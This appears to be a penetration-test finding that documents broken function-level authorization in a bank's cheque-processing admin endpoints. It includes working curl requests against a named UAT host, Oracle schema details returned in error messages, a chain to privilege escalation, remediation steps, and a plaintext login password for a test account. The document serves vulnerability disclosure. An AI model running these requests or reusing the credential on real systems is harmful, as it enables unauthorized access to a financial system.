# CAND-03 — BFLA Write: Masters Write Endpoints Reachable by Non-Admin Roles

## Summary
**CVSS 3.1: 8.8 (High)** — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`
- Attack vector: Network (authenticated API)
- Attack complexity: Low
- Privileges required: Low (valid Maker/Checker/Report session)
- User interaction: None
- Scope: Unchanged
- Confidentiality: High (schema owner, constraint names, DB structure)
- Integrity: High (write endpoints reach controller/DB; chains to privilege escalation)
- Availability: None

---

## Steps to Reproduce
**Prerequisites:** Valid low-privilege account (Maker `C57708`, Checker `C57492`, or Report `C54369`)

**Step 1 — Login and get dashboard token:**
```bash
# Use cp_login.py to login and extract cookies/token
python3 cp_login.py C57708 "shubH@221133"
```

**Step 2 — Stamp Masters page:**
```bash
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SetNavigationStamp" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "menuUrl=~/Masters/Master/UserMaster"
```

**Step 3 — Call write endpoints with invalid payloads:**
```bash
# SaveUserRoles
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveUserRoles" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -H "X-Requested-With: XMLHttpRequest" \
  -d "userId=999999&roleIds=1"

# SaveRole
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveRole" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -d "RoleCode=&RoleName=&Status=A"

# SaveUser
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveUser" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -d "UserCode="

# SaveRoleMenus
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveRoleMenus" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -d "roleId=999999"

# SaveRoleAmountRange
curl -k -X POST "https://ctsuat.rbl.bank.in:9443/chequeprocessing/Masters/Master/SaveRoleAmountRange" \
  -b cookies.txt \
  -H "RequestVerificationToken: <TOKEN>" \
  -d "roleId=999999"
```

**Expected (vulnerable):** HTTP 200 with Oracle FK errors:
```json
{"success":false,"message":"ORA-02291: integrity constraint (CTS_ORACLE.FK_USERROLES_USER) violated - parent key not found"}
{"success":false,"message":"Role Code is required."}
{"success":false,"message":"User Code is required."}
{"success":false,"message":"ORA-02291: integrity constraint (CTS_ORACLE.SYS_C009108) violated - parent key not found"}
{"success":false,"message":"ORA-02291: integrity constraint (CTS_ORACLE.FK_RAR_ROLE) violated - parent key not found"}
```

**Fixed behavior:** HTTP 403 or AccessDenied page — server checks admin role before reaching controller.

---

## Proof of Impact
- **All 3 non-admin roles** (Maker, Checker, Report) reach identical DB errors
- **Schema disclosure:** `CTS_ORACLE` schema owner, constraint names (`FK_USERROLES_USER`, `SYS_C009108`, `FK_RAR_ROLE`)
- **Chaining:** Valid payload on `SaveUserRoles` → CAND-05 (Maker → Admin escalation)
- **Control endpoints** (`ReleaseItem`, `SubmitRetrigger`) properly return AccessDenied for these roles

---

## Impact
- **Write BFLA on admin surface** — low-priv roles reach controller/DB logic
- **Chaining to privilege escalation** — CAND-05 (valid payload escalates Maker → Admin)
- **Schema reconnaissance** — Oracle constraint/table naming aids SQLi/debugging
- **Compliance:** Unauthorized write access to admin functions

---

## Remediation
1. Add `[Authorize(Roles = "Administrator")]` to all `/Masters/Master/*` write actions
2. Validate caller role before any DB write operation
3. Return generic error messages (no Oracle constraint names)
4. Implement function-level authorization middleware

---

## References
- Validation record: `state/validations/CAND-03.json`
- Related: CAND-02 (read BFLA), CAND-05 (privilege escalation)
- Evidence: `recon/wo_maker.txt`, `wo_checker.txt`, `wo_report.txt`, `cp_write_oracle.py`